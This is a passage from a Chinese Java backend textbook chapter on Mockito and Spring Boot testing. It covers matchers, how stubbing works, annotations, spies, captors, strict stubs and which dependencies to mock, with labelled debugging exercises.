-\> at ...OverloadNeverTest.neverWithAnyPassesEvenThoughEventWasPublished(OverloadNeverTest.java:22) But invoked here:

-\> at ...OverloadNeverTest.neverWithAnyPassesEvenThoughEventWasPublished(OverloadNeverTest.java:18) with arguments: \[OrderCreatedEvent\[orderId=1, orderNo=X, userId=7, totalAmount=1\]\]

### 原因在 Java 的重载解析： ApplicationEventPublisher 有 publishEvent(ApplicationEvent) 和 publishEvent(Object) 两个方法，泛型的 any() 两个都能匹配，编译器选择了参数类型更具体的

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

publishEvent(ApplicationEvent) 。而 OrderCreatedEvent 是一个普通的 record，实际调用的是 publishEvent(Object) 。验证的是 A 方法“从未被调用”，调用的却是 B 方法，断言自然永远成立。 **正确写法**：用带类型的匹配器 any(OrderCreatedEvent.class) 或 any(Object.class) 明确选中重载； 更简单的是 verifyNoInteractions(eventPublisher) 。养成习惯：**每写一个 never()** **，先故意让它失败** **一次**，确认它真的能失败。

### 49.3.4 参数匹配器与混用规则

参数不确定、或者不关心具体值时，用**参数匹配器（Argument Matcher）**代替具体参数。它们都是 org.mockito.ArgumentMatchers 的静态方法：

| **匹配器** | **含义** |
| --- | --- |
| any() 、 any(Order.class) | 任意值；带类型的版本还会检查类型，并且不匹配 null |
| anyLong() 、 anyInt() 、 anyString() 、 anyList() | 任意该类型的值（不匹配 null ） |
| eq(5L) | 等于某个值，用于和其他匹配器混用 |
| isNull() 、 notNull() | 是或不是 null |
| argThat(k -\> k.isBlank()) | 满足一个条件，条件用 lambda 描述 |

使用匹配器有一条硬性规则：**一个方法调用中，只要有一个参数用了匹配器，所有参数都必须用匹配器**。具体 值要包一层 eq(...) 。

**调试训练** **InvalidUseOfMatchersException——匹配器与原始值混用** **现象（Symptom）**：一行看似正常的打桩代码让测试直接报错，被测代码一行都没执行。

**Java**

when(productMapper.decreaseStock(anyLong(), 2)).thenReturn(1);

**错误信息（Error Message）**：

org.mockito.exceptions.misusing.InvalidUseOfMatchersException: Invalid use of argument matchers!

2 matchers expected, 1 recorded: -\> at ...experiments.MatcherMixTest.mixMatchersAndRawValues(MatcherMixTest.java:14)

This exception may occur if matchers are combined with raw values: //incorrect:

 someMethod(any(), "raw String"); When using matchers, all arguments have to be provided by matchers.

For example: //correct:

 someMethod(any(), eq("String by matcher"));

**可能原因（Possible Causes）**：1. 同一次调用中混用了匹配器和具体值；2. 在打桩或验证之外的地方 调用了匹配器（例如把 any() 的结果存进变量再使用）；3. 把匹配器用在了 Mockito 拦截不到的调用 上（例如普通的 static 方法；Mockito 5 默认的 inline mock maker 已经能拦截 final 方法，见 49.3.5 节），留下的匹配器被下一次打桩“认领”。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**排查过程（Investigation）**：1. 看报错中的“2 matchers expected, 1 recorded”：方法有 2 个参 数，只记录到 1 个匹配器，说明另一个参数是原始值；2. 按报错给出的行号找到这一行，逐个检查参 数。

**根本原因（Root Cause）**： `anyLong()` 并不是“一个能匹配任何数的特殊值”，它只是把一个匹配器 压进 Mockito 的线程内栈，然后返回 0。Mockito 拦截到 `decreaseStock(0, 2)` 这次调用时，按参数 个数从栈中取匹配器，只取到 1 个，无法判断哪个参数对应哪个匹配器，于是报错（原理见 49.3.5 节）。

**修复（Fix）**：

**Java**

` when(productMapper.decreaseStock(anyLong(), eq(2))).thenReturn(1);    `` //  `_全部用匹配器_ `when(productMapper.decreaseStock(5L`, ` 2)).thenReturn(1);               `` //  `_或者全部用具体值_

**预防（Prevention）**：能用具体值就用具体值，测试更精确；只有“不关心”的参数才用匹配器，并且 同一调用里统一风格。

### 49.3.5 Mockito 的工作原理 ADVANCED

`when(productMapper.decreaseStock(5L, 2)).thenReturn(1)` 这行代码有一个初学者常有的疑问：括号里的 `decreaseStock(5L, 2)` 是一次真实的调用，它在 `when(...)` 执行之前就已经返回了 0， `when` 怎么知道你要 打桩的是哪个方法？

**深入原理** **打桩其实是“先调用，再认领”** Mockito 5 默认使用 **inline mock maker**：借助 ByteBuddy 和 Java 的 Instrumentation 机制修改类 的字节码，所以连 final 类、record 都能被 mock（第 32 章提到过）。替身的每个方法都被改写成“把 调用交给 Mockito 的处理器”。

1. 执行 `productMapper.decreaseStock(5L, 2)` ：处理器把这次调用（方法、参数、匹配器）记录下 来，作为当前线程的“正在进行的打桩”（ongoing stubbing），然后返回默认值 0。
2. `when(0)` 收到的参数其实毫无用处，它真正做的是从线程上下文中取出“刚才那次调用”。
3. `thenReturn(1)` 把答案挂到这次调用上，并把它从“已发生的调用”中移除，所以打桩时的那次调用 不会被 `verify` 统计。
4. 被测代码再次以相同参数调用时，处理器找到匹配的桩，返回 1。 匹配器的原理类似： `anyLong()` 、 `eq(2)` 各自往线程内的栈里压入一个匹配器并返回一个占位值（0、 `null` 、 `false` ）。处理器拦截到调用时，如果栈里有匹配器，就要求个数等于参数个数，否则抛出 `InvalidUseOfMatchersException` 。

这个机制解释了好几个现象：为什么 `when(...)` 里不能放返回 `void` 的方法（49.6 节）；为什么对 Spy 使用 `when(spy.`方法`())` 会先执行真实方法（49.4.2 节）；为什么 Mockito 默认无法拦截 static 方 法（需要 `mockStatic` ，而那通常意味着代码该重构了）。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

测试代码 替身 productMapper Mockito 处理器

decreaseStock(5L, 2)

| 返回默认值 0when(0).thenReturn(1) | 记录调用，作为正在进行的打桩 |
| --- | --- |
| 返回默认值 0when(0).thenReturn(1) |  |
| 被测代码再次调用 decreaseStock(5L, 2) | 把答案 1 挂到刚才的调用上查找匹配的桩 |
|  | 把答案 1 挂到刚才的调用上查找匹配的桩 |

返回 1，并记录这次调用供 verify 使用

### 重要说明 运行测试时的 Mockito 代理警告

### 第 30 章提到过，在 JDK 21 上运行测试会看到下面的警告（本章工程未配置前的真实输出，节选）：

Mockito is currently self-attaching to enable the inline-mock-maker. This will no longer work in future releases of the JDK. Please add Mockito as an agent to your build ... WARNING: A Java agent has been loaded dynamically (...\\byte-buddy-agent-1.17.8.jar) WARNING: Dynamic loading of agents will be disallowed by default in a future release

### inline mock maker 需要一个 Java 代理（Java Agent），Mockito 默认在运行时把自己动态挂载上 去，而 JDK 21 已经宣布未来会禁止动态加载代理。解决办法是在启动测试 JVM 时就以 -javaagent 加 载 Mockito：

**pom.xml（节选）** **XML**

\<properties\> \<argLine\>\</argLine\> _\<!-- 供 @{argLine} 引用；JaCoCo 或 -DargLine 会往里追加 --\>_ \</properties\>

_\<!-- build/plugins 中： --\>_ \<plugin\>

 \<groupId\>org.apache.maven.plugins\</groupId\> \<artifactId\>maven-dependency-plugin\</artifactId\>

 \<executions\> \<execution\>\<goals\>\<goal\>properties\</goal\>\</goals\>\</execution\>

 \</executions\> \</plugin\>

\<plugin\> \<groupId\>org.apache.maven.plugins\</groupId\>

 \<artifactId\>maven-surefire-plugin\</artifactId\> \<configuration\>

 \<argLine\>@{argLine} -javaagent:${org.mockito:mockito-core:jar}\</argLine\> \</configuration\>

\</plugin\>

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

dependency:properties 为每个依赖生成一个“jar 文件路径”属性， ${org.mockito:mockito- core:jar} 就是 Mockito jar 的位置； @{argLine} 是 surefire 的延迟求值语法，用来保留 JaCoCo（第 48 章）或命令行 -DargLine=... 追加的参数。属性必须先声明（哪怕是空的），否则 @{argLine} 会 原样传给 JVM，导致测试进程无法启动。配置之后两条警告都消失了，只剩一行无害的 Sharing is only supported for boot loader classes ... ，它来自 JDK 的类数据共享（CDS），不影响测试。

### 49.4 Mockito 注解 MUST KNOW

### 每个测试都写 mock(ProductMapper.class) 很啰嗦。Mockito 提供了一组注解，配合 JUnit 5 扩展自动完成 创建和注入。

## 49.4.1 @ExtendWith(MockitoExtension.class)、@Mock 与 @InjectMocks

### OrderEventListener 是第 39 章的事务事件监听器：事务提交之后，把下单事件交给 NotificationSender 发

### 送通知。第 39 章说过“监听器内部要自己处理失败”，本章的版本捕获了异常并记录日志，交给补偿任务重 发。它只有一个依赖，正好用来演示注解：

**src/test/java/com/example/minimall/event/OrderEventListenerTest.java** **Java**

@ExtendWith({MockitoExtension.class, OutputCaptureExtension.class}) class OrderEventListenerTest {

 @Mock NotificationSender notificationSender; _// 外部通知系统的替身_

 @InjectMocks OrderEventListener listener; _// 被测对象：Mockito 用构造器注入替身_

| private | final OrderCreatedEvent event = new |  | OrderCreatedEvent(1001L, |
| --- | --- | --- | --- |
|  | "20260315083000700123456", 7L, new |  | BigDecimal("13257.00")); |
| @Test |  |  |  |
| void | forwardsEventToNotificationSender() { |  |  |

 listener.onOrderCreated(event);

 verify(notificationSender).sendOrderCreated(event); }

 @Test void notificationFailureIsLoggedNotThrown(CapturedOutput output) {

 _// void 方法不能写 when(...)，要用 doThrow(...).when(mock).方法(...)_ doThrow(new IllegalStateException("短信网关超时"))

 .when(notificationSender).sendOrderCreated(any());

 assertThatCode(() -\> listener.onOrderCreated(event)).doesNotThrowAnyException(); verify(notificationSender).sendOrderCreated(event);

 assertThat(output).contains("order notification failed, " + "orderNo=20260315083000700123456, reason=短信网关超时");

 } }

### 三个注解的分工：

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

- `@ExtendWith(MockitoExtension.class)` ：把 Mockito 接入 JUnit 5 的生命周期。每个测试方法执行前， 它扫描测试类中的注解字段，创建替身并完成注入；测试结束后检查有没有多余的桩（49.6.3 节）。 JUnit 5 每个测试方法都会新建测试类实例（第 48 章），所以每个测试拿到的都是全新的替身，互不影 响。
- `@Mock` ：为字段创建一个替身，等价于 `mock(NotificationSender.class)` 。
- `@InjectMocks` ：创建被测对象，并把 `@Mock` 、 `@Spy` 字段注入进去。它的策略按顺序是：**构造器注入**（选 择参数最多的构造器，按类型匹配替身）→ setter 注入 → 字段注入。

第二个测试还用到了 Spring Boot 的 `OutputCaptureExtension` ：它捕获测试期间的控制台输出，用来断言 “失败被记录进了日志”。日志是这个监听器对外可观察的行为之一，值得断言（第 35、36 章）。

**警告** **@InjectMocks 的“静默失败”** `@InjectMocks` 找不到可注入的替身时**不会报错**。构造器注入时，没有对应替身的参数会传入 `null` ；字 段注入时，没有匹配的字段保持 `null` 。测试往往在被测方法内部才以 `NullPointerException` 失败，离 真正的原因很远。49.8 节会看到一个真实的例子： `OrderService` 的构造器需要 `Clock` ，测试里没有 `Clock` 类型的替身，Mockito 就悄悄传了 `null` 。所以依赖较多、或者有不该 mock 的依赖时，**在** `@BeforeEach` **中手工** `new` **被测对象**往往更清楚。

**调试训练** **@InjectMocks 字段为 null** **现象（Symptom）**：同事从网上复制了一个测试类， `@Mock` 和 `@InjectMocks` 都写了，运行时第一行 就空指针。

**Java**

`class` `NoExtensionTest` { ` //  `_类上没有_`  @ExtendWith ` `@Mock`

```
    NotificationSender notificationSender;    @InjectMocks
    OrderEventListener listener;    @Test
```

 `void` `forwardsEvent() {` `         listener.onOrderCreated(event);        `` // event  `_的定义略_

```
        verify(notificationSender).sendOrderCreated(event);    }
}
```

**错误信息（Error Message）**：

```
java.lang.NullPointerException: Cannot invoke "com.example.minimall.event.OrderEventListener.onOrderCreated(com.example.minimall.event.OrderCreatedEvent)" because "this.listener" is null    at com.example.minimall.experiments.NoExtensionTest.forwardsEvent(NoExtensionTest.java:25)
```

**可能原因（Possible Causes）**：1. 测试类上没有 `@ExtendWith(MockitoExtension.class)` ，注解没人处 理；2. 导入了 JUnit 4 的 `org.junit.Test` ，而项目又带着 JUnit Vintage 引擎：测试按 JUnit 4 运行， JUnit 5 的扩展不生效（没有 Vintage 时这个测试根本不会运行，第 48 章）；3. 被测类没有可用的构 造器或字段， `@InjectMocks` 无法实例化。

**排查过程（Investigation）**：1. JDK 的“有帮助的空指针信息”直接指出 `this.listener` 为 `null` ： 不是被测代码出错，而是被测对象根本没被创建；2. 检查类上的注解和 `@Test` 的 import。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**根本原因（Root Cause）**： @Mock 、 @InjectMocks 只是标记，必须有人去处理它们。处理者是 MockitoExtension （或者手工调用 MockitoAnnotations.openMocks(this) ），缺少它时字段保持默认值 null 。

**修复（Fix）**：

**Java**

@ExtendWith(MockitoExtension.class) class OrderEventListenerTest { ... }

**预防（Prevention）**：用 IDEA 的 JUnit 5 模板创建测试类，在团队的测试模板中固定好 @ExtendWith(MockitoExtension.class) 。另外要知道，Spring Boot 3.5 自带一个测试监听器 MockitoTestExecutionListener （3.4 起与 @MockBean 一起被标记为弃用），它会顺带初始化 Spring 测试类里的 @Mock 字段，但这样得到的替身**不在 Spring 容器中**（练习 49-13 会看到后果）。不要依 赖这种隐式行为：纯单元测试显式写扩展，Spring 测试用 @MockitoBean 。

### 49.4.2 @Spy：部分替换真实对象

**@Spy** （或 spy(对象) ）包装一个真实对象：没有打桩的方法执行真实逻辑，打过桩的方法返回桩的值，所有 调用都被记录。

**MockitoBasicsTest.java（节选）** **Java** List\<String\> orderNos = spy(new ArrayList\<String\>());

orderNos.add("20260315083000700123456"); _// 真实的 add_ doReturn(100).when(orderNos).size(); _// 只替换 size()_

System.out.println("get(0) -\> " + orderNos.get(0)); _// 真实的 get_ System.out.println("size() -\> " + orderNos.size()); _// 被替换的 size_

verify(orderNos).add("20260315083000700123456");

get(0) -\> 20260315083000700123456 size() -\> 100

**常见错误** **对 Spy 使用 when(...)，真实方法先被执行了** **错误写法**：

**Java**

List\<String\> orderNos = spy(new ArrayList\<String\>()); when(orderNos.get(0)).thenReturn("20260315083000700123456");

**后果**：测试在打桩这一行就失败了（真实输出）： java.lang.IndexOutOfBoundsException: Index 0 out of bounds for length 0 。按 49.3.5 节的原理， when(...) 之前要先调用一次 orderNos.get(0) ；对 Spy 来说这是**真实调用**，空列表的 get(0) 当然越界。如果真实方法有副作用（写文件、发请求），副 作用也已经发生了。

**正确写法**：对 Spy 一律用 doReturn(...).when(spy).方法(...) ，这种写法不会调用真实方法。

Spy 在业务测试中用得不多。它最合理的用途是“真实行为基本没问题，只想替换其中一个慢的或不确定的方 法”，或者给遗留代码补测试时的过渡手段。**不要 spy 被测类本身**——“被测对象的一部分是真的、一部分 是假的”，这样的测试证明不了任何事情（49.7 节）。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

## 49.4.3 @Captor

### @Captor 声明一个参数捕获器，49.5 节详细讲解。用注解而不是 ArgumentCaptor.forClass(List.class) 的 好处是泛型： @Captor ArgumentCaptor\<List\<OrderItem\>\> linesCaptor; 能直接得到带泛型的捕获器，没有 “未检查的类型转换”警告。

### 最佳实践 一个 Mockito 测试类的标准骨架

1. 类上写 @ExtendWith(MockitoExtension.class) ；
2. 每个需要替换的依赖一个 @Mock 字段，名字与生产代码中的字段相同，便于对照阅读；
3. 依赖少且都适合 mock 时用 @InjectMocks ；有 Clock 这类不该 mock 的依赖时，在 @BeforeEach 中手工 new ；
4. 每个测试按 Given-When-Then（第 48 章的 AAA）分成三段，中间空一行；
5. 断言优先检查结果与对外可观察的副作用，再验证必要的交互。

### 49.5 ArgumentCaptor：验证传给依赖的参数 MUST KNOW

createOrder 最重要的结果之一，是它交给 OrderMapper.insert 的那个 Order 对象：总金额是否按数据库 中的价格计算、状态是否为 PENDING\_PAYMENT 、创建时间是否来自注入的时钟。这个对象是在方法**内部** new 出来的，测试手里没有它的引用； Order 实体也没有重写 equals （第 30 章解释过实体不用 @Data ）， verify(orderMapper).insert(某个期望对象) 只能按引用比较，必然失败。

### 参数捕获器（ArgumentCaptor）解决的正是这个问题：在验证时把实际传入的参数“抓”出来，交给 AssertJ 逐个字段断言。

**OrderServiceTest.java（节选，完整测试见 49.8 节）** **Java**

@Captor ArgumentCaptor\<Order\> orderCaptor;

@Captor ArgumentCaptor\<List\<OrderItem\>\> linesCaptor;

_// ……调用 orderService.createOrder(7L, orderOf(16, 2, 5, 1)) 之后：_ then(orderMapper).should().insert(orderCaptor.capture()); _// 验证并捕获_

Order saved = orderCaptor.getValue(); assertThat(saved.getTotalAmount()).isEqualByComparingTo("13257.00");

assertThat(saved.getStatus()).isEqualTo(OrderStatus.PENDING\_PAYMENT); assertThat(saved.getCreatedAt()).isEqualTo(LocalDateTime.of(2026, 3, 15, 8, 30));

then(orderItemMapper).should().insertBatch(eq(1001L), linesCaptor.capture()); assertThat(linesCaptor.getValue())

 .extracting(OrderItem::getProductId, OrderItem::getUnitPrice, OrderItem::getQuantity) .containsExactly(tuple(5L, new BigDecimal("12999.00"), 1),

 tuple(16L, new BigDecimal("129.00"), 2));

then(...).should() 是 verify(...) 的 BDD 写法（49.6.2 节）。 capture() 本身也是一个匹配器，所以第 二个验证中的 1001L 必须写成 eq(1001L) ——混用规则同样适用。金额用 isEqualByComparingTo 比较，避 免 BigDecimal 的精度陷阱（第 48 章）；明细用 extracting 一次抽取三个字段，再与 tuple 逐行比较。 同一个方法被调用多次时， getValue() 返回最后一次的参数， getAllValues() 按调用顺序返回全部参数。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**什么时候用捕获器，什么时候用** `argThat` **？** 只关心一个简单条件时， `argThat(e ->` `e.orderNo().equals(no))` 写在一行里更紧凑（配套工程的 `OrderFlowIT` 就这样验证通知）。要检查多个字 段时用捕获器：AssertJ 的失败信息会精确地告诉你哪个字段不对，而 `argThat` 失败时只能告诉你“参数不 同”。另外，**捕获器只用在验证中，不要用在打桩中**： `when(mapper.insert(captor.capture()))` 能编译，但 它让桩匹配任何参数，又把“捕获”这件事藏进了准备阶段，读者很难看懂测试在检查什么。

**常见错误** **捕获器拿到的是引用，不是调用那一刻的快照** **错误认识**：“捕获器记录的是调用发生时参数的样子。”

**实验**：先以 `PENDING_PAYMENT` 状态调用 `orderMapper.insert(order)` ，调用之后再把同一个对象的状态 改成 `PAID` ，最后捕获并打印（真实输出）：

` >>>  `捕获到的状态：`PAID`

捕获器保存的是对象引用。如果被测代码在调用依赖之后继续修改这个对象，你断言到的是**最终状态**， 而不是传给依赖时的状态。被测代码“先保存、再修改”时（例如先 insert 再回填某个字段），要么在 `doAnswer` 中当场复制或断言参数（49.6.1 节），要么改用不可变对象（record）作为参数——这也是 DTO 用 record 的又一个好处。

### 49.6 void 方法、BDDMockito 与严格桩 SHOULD KNOW

### 49.6.1 void 方法：doThrow、doNothing、doAnswer

`NotificationSender.sendOrderCreated(event)` 返回 `void` 。想让它抛出异常，第一反应是照搬 `when(...)` ， 但编译器不同意：

**Java**

`when(sender.sendOrderCreated(event)).thenThrow(new` `IllegalStateException`("短信网关超时"`));`

```
[ERROR] .../VoidWhenTest.java:[17,37] 'void' type not allowed here
```

中文环境下的 javac 报错为 错误: 此处不允许使用 '空' 类型 。 `when(T methodCall)` 需要一个返回值作为参 数， `void` 方法没有返回值，这一行根本无法编译。对 void 方法要把顺序倒过来，**先写行为，再写调用**：

| **写法** | **作用** |
| --- | --- |
| `doThrow(`异常`).when(mock).`方法(参数) | 调用时抛出异常 |
| `doNothing().when(mock).`方法(参数) | 什么都不做（mock 的 void 方法默认就是这样） |
| `doAnswer(invocation -> {...}).when(mock).`方法(参数) | 执行自定义逻辑，可以读取参数 |
| `doReturn(`值`).when(spy).`方法(参数) | 用于 Spy，避免执行真实方法（49.4.2 节） |

49.4.1 节的 `OrderEventListenerTest` 已经用 `doThrow` 模拟了“短信网关超时”。 `doNothing()` 单独使用的 意义不大，它主要出现在两个地方：给 Spy 的 void 方法“关掉”真实行为，以及连续打桩，例如 `doThrow(e).doNothing().when(sender).sendOrderCreated(any())` 表示“第一次失败、第二次成功”，适合 测试重试逻辑（第 47 章）。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

doAnswer （BDD 写法是 willAnswer ）最有用。MyBatis 的 useGeneratedKeys 会在 insert 之后把自增主 键回填到对象上， OrderService 紧接着用 order.getId() 保存明细。替身不会回填主键， order.getId() 永 远是 null 。用 doAnswer 模拟这个行为：

**OrderServiceTest.java（节选）** **Java**

willAnswer(invocation -\> { _// 模拟 useGeneratedKeys 回填主键_ Order order = invocation.getArgument(0);

 order.setId(1001L); return 1; _// insert 返回影响行数_

}).given(orderMapper).insert(any(Order.class));

invocation.getArgument(0) 取得被测代码传入的第一个参数。对返回值不是 void 的方法，

when(...).thenAnswer(...) 与 doAnswer(...).when(...) 等价；对 void 方法只能用后者。**Answer 里只做** **“依赖本来就会做的事”**（回填主键、记录参数），不要在里面写业务逻辑，否则你是在测试中重新实现了一 遍依赖。

### 49.6.2 BDDMockito：Given-When-Then 风格

第 48 章介绍过 Given-When-Then 结构。 when(...) 这个名字放在 Given 段里读起来别扭，**BDDMockito** 提供了一套同义的方法，让测试读起来与结构一致：

| **经典写法（Mockito）** | **BDD 写法（BDDMockito）** |
| --- | --- |
| when(m.foo()).thenReturn(x) | given(m.foo()).willReturn(x) |
| when(m.foo()).thenThrow(e) | given(m.foo()).willThrow(e) |
| doThrow(e).when(m).bar() | willThrow(e).given(m).bar() |
| doAnswer(a).when(m).bar() | willAnswer(a).given(m).bar() |
| verify(m).foo() | then(m).should().foo() |
| verify(m, never()).foo() | then(m).should(never()).foo() |
| verifyNoInteractions(m) | then(m).shouldHaveNoInteractions() |

两套写法底层完全相同，可以混用，但同一个项目最好统一。本章 49.8 节之后的测试统一采用 BDD 写法；

需要注意 then 这个名字与 AssertJ 的 then （BDD 风格断言）同名，静态导入时只导入其中一个。

### 49.6.3 严格桩：UnnecessaryStubbingException 与 PotentialStubbingProblem

MockitoExtension 默认使用**严格桩（Strict Stubs）**模式，它会主动报告两类“测试代码本身的问题”：

1. **多余的桩**：测试结束时，有打过桩却从未被调用的方法，报 UnnecessaryStubbingException ；
2. **参数不匹配的桩**：被测代码调用了一个打过桩的方法，但参数与桩不同，报 PotentialStubbingProblem 。

初学者常觉得这是 Mockito 在“找茬”，其实它在帮你发现测试与被测代码之间的误解。

**调试训练** **UnnecessaryStubbingException——从成功用例复制来的桩**

**现象（Symptom）**：为“库存不足”写了一个新测试，被测代码的行为完全符合预期，测试却报错。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**Java**

@Test void insufficientStock() {

 given(productMapper.decreaseStock(18L, 13)).willReturn(0); given(productMapper.findById(18L)).willReturn(Optional.of(

 aProduct().id(18).name("人体工学键盘").price("699.00").stock(12).build())); given(orderNoGenerator.next()).willReturn(ORDER\_NO); _// 从“成功用例”复制过来的_

 assertThatThrownBy(() -\> orderService.createOrder(7L, orderOf(18, 13))); }

### 错误信息（Error Message）：

org.mockito.exceptions.misusing.UnnecessaryStubbingException: Unnecessary stubbings detected.

Clean & maintainable test code requires zero unnecessary code. Following stubbings are unnecessary (click to navigate to relevant line of code): 1. -\> at com.example.minimall.experiments.UnnecessaryStubTest.insufficientStock( UnnecessaryStubTest.java:44)

Please remove unnecessary stubbings or use 'lenient' strictness. More info: javadoc for UnnecessaryStubbingException class.

 at org.mockito.junit.jupiter.MockitoExtension.lambda$afterEach$2(MockitoExtension.java:200)

### 可能原因（Possible Causes）：1. 从别的用例复制了准备代码，其中一部分与本用例无关；2. 被测代 码走了与预期不同的分支，某个桩没被用到；3. 桩写在 @BeforeEach 中，只有部分测试用得到。 排查过程（Investigation）：1. 按报错给出的行号（第 44 行）找到那个桩：

### orderNoGenerator.next() ；2. 想一想被测代码在这个场景下会不会调用它——库存不足时在扣减阶段 就抛出异常，根本走不到生成订单号那一步；3. 注意异常栈来自 MockitoExtension.afterEach ：检查发 生在测试方法结束之后。

### 根本原因（Root Cause）：这个桩描述了一个不会发生的交互。它不影响本次结果，却误导读者以为 “库存不足时也会生成订单号”，而且被测代码将来真的去调用它时，测试也不会提醒你。 修复（Fix）：删掉这一行；如果想表达“不会生成订单号”，就把它写成断言：

**Java**

then(orderNoGenerator).shouldHaveNoInteractions();

### 预防（Prevention）：每个测试只准备与本用例有关的数据；共用的准备代码确实只被部分测试使用

### 时，用 lenient().when(...) 只放宽那一个桩。不要为了让报错消失而在整个类上写 @MockitoSettings(strictness = Strictness.LENIENT) ，那等于关掉了这位免费的审查员。

### 参数不匹配的例子更有意思。下面的测试以为两行 16 号商品会分别扣减 1 件：

**Java**

given(productMapper.decreaseStock(16L, 1)).willReturn(1); given(productMapper.findById(16L)).willReturn(Optional.of(aProduct().id(16).build()));

orderService.createOrder(7L, orderOf(16, 1, 16, 1));

### 严格桩立刻指出了误解（真实输出，节选）：

org.mockito.exceptions.misusing.PotentialStubbingProblem: Strict stubbing argument mismatch. Please check:

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试 `  - this invocation of 'decreaseStock' method: `

```
    productMapper.decreaseStock(16L, 2);
    -> at com.example.minimall.service.OrderService.lambda$createOrder$0(OrderService.java:67) - has following stubbing(s) with different arguments:
    1. productMapper.decreaseStock(16L, 1);
      -> at com.example.minimall.experiments.ArgMismatchTest.mergedQuantity(ArgMismatchTest.java:40)Typically, stubbing argument mismatch indicates user mistake when writing tests.
```

`OrderService` 会先把同一商品的数量合并（第 39 章），实际调用的是 `decreaseStock(16L, 2)` 。如果没有 严格桩，这次调用会悄悄得到默认值 0，测试失败在“库存不足”这样一个毫不相干的地方，排查要绕很大一 圈。

**最佳实践** **把严格桩当作测试的“编译器”** 保持 `MockitoExtension` 的默认严格模式。看到 `UnnecessaryStubbingException` ，先问“这个桩描述的 交互真的会发生吗”；看到 `PotentialStubbingProblem` ，先问“被测代码实际用什么参数调用”。确实 需要宽松时，只对单个桩使用 `lenient()` ，并写注释说明原因。

### 49.7 该 mock 什么、不该 mock 什么 MUST KNOW

学会 Mockito 之后，最常见的问题不是“不会 mock”，而是“什么都 mock”。本节回答三个问题：替身 和真实对象各有什么代价？哪些依赖应该替换？哪些绝对不该替换？

### 49.7.1 Mock 与真实对象

| **对比项** | **Mock（替身）** | **真实对象** |
| --- | --- | --- |
| 速度 | 毫秒级，不碰网络和磁盘 | 取决于依赖，数据库、网络会慢几个数量级 |
| 确定性 | 完全由测试控制 | 受时间、数据、网络、并发影响 |
| 制造异常场景 | 一行 `willThrow` | 往往很难 |
| 可信度 | 只证明“在假设成立时”逻辑正确 | 证明真实组合在一起也正确 |
| 与实现的耦合 | 打桩和验证都依赖“怎样调用依赖”，耦合高 | 只依赖输入输出，耦合低 |

最后一行最容易被忽视：**每一个桩、每一个** `verify` **，都把测试绑定在“被测代码怎样调用依赖”上**。调用方 式变了，哪怕结果完全一样，测试也要跟着改。所以 mock 不是免费的，它用“耦合”换来了“速度和可控 性”。

### 49.7.2 What should be mocked：应该替换的依赖

1. **外部系统**：短信、推送、支付平台、第三方 API、消息队列。它们有真实副作用、依赖网络、不受你控 制。MiniMall 的 `NotificationSender` 在任何层次的测试中都被替换，连端到端测试 `OrderFlowIT` 也不 例外。
2. **慢的依赖**：数据库、文件系统、远程调用。Service 单元测试中替换 Mapper，SQL 留给 Mapper 自己的 测试。
3. **非确定性依赖**：随机数、UUID、当前时间。 `OrderNoGenerator` 含随机数，单元测试中替换成返回固定订 单号的替身；时间则用 `Clock.fixed` （它不是 mock，见下文）。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

4. **跨边界的协作者**：另一个模块的 Service、另一个微服务的客户端。替换它，让本模块的测试不因别人的 改动而失败；边界本身由集成测试保护（服务之间的调用与容错见第 58 章）。

## 49.7.3 What should NOT be mocked：不该替换的东西

1. **值对象、DTO、record、实体**。 CreateOrderRequest 、 Product 直接 new ，或者用测试数据构建器

### （49.14 节）创建。它们没有行为可言，mock 它们只会让测试变长、变脆弱。

2. **被测类本身**。不要 spy OrderService 再替换它的某个方法：一半真一半假的对象，测试结果说明不了任 何事情。如果觉得必须这样做，通常说明这个类做了太多事情，应该拆分（第 55 章）。
3. **简单的纯函数和工具**。 OrderItem.subtotal() 这种“输入决定输出”的代码，用真实的就好；用 mock 替换它，等于把要测的计算换成了你预先写好的答案。
4. **Clock 这类有现成 Fake 的类型**。 Clock.fixed 比 mock(Clock.class) 更简单，而且不需要知道 LocalDateTime.now(clock) 内部调用了 instant() 和 getZone() 。
5. **你不拥有、并且行为复杂的类型**，例如 RestClient 、 JdbcTemplate 、 HttpServletRequest 。为

RestClient 的链式调用逐层打桩，测试会比代码还长，而且你并不真正知道它在各种错误下的行为。更 好的做法是**自己封装一个接口**（例如 PaymentClient ），业务代码依赖这个接口，单元测试 mock 它；接 口的实现则用集成测试验证（第 57 章会用 Spring 的 MockRestServiceServer 测试基于 RestClient 的 客户端）。 ApplicationEventPublisher 是个例外：它只有 publishEvent 一组重载方法，行为简单稳 定，mock 它是安全的（注意 49.3.3 节的重载陷阱）。

## 49.7.4 Over-mocking：一个总能通过的测试（反例）

### 过度 mock（Over-mocking）是指测试替换了本该真实的东西，或者验证了本不该关心的交互。下面这个 测试在配套工程中真实存在（ antipattern/OverMockedOrderServiceTest ，作为反面教材保留），它能通过， 看起来也很“全面”：

**src/test/java/com/example/minimall/antipattern/OverMockedOrderServiceTest.java（节选）** **Java**

@Mock Clock clock; _// ✗ 连时钟也 mock_ @InjectMocks OrderService orderService;

@Test void createOrder() {

 CreateOrderRequest request = mock(CreateOrderRequest.class); _// ✗ mock 一个 record_ OrderItemRequest item = mock(OrderItemRequest.class);

 Product product = mock(Product.class); _// ✗ mock 实体_ when(request.items()).thenReturn(List.of(item));

 when(item.productId()).thenReturn(5L); when(item.quantity()).thenReturn(2);

 when(product.getPrice()).thenReturn(new BigDecimal("12999.00")); when(productMapper.decreaseStock(5L, 2)).thenReturn(1);

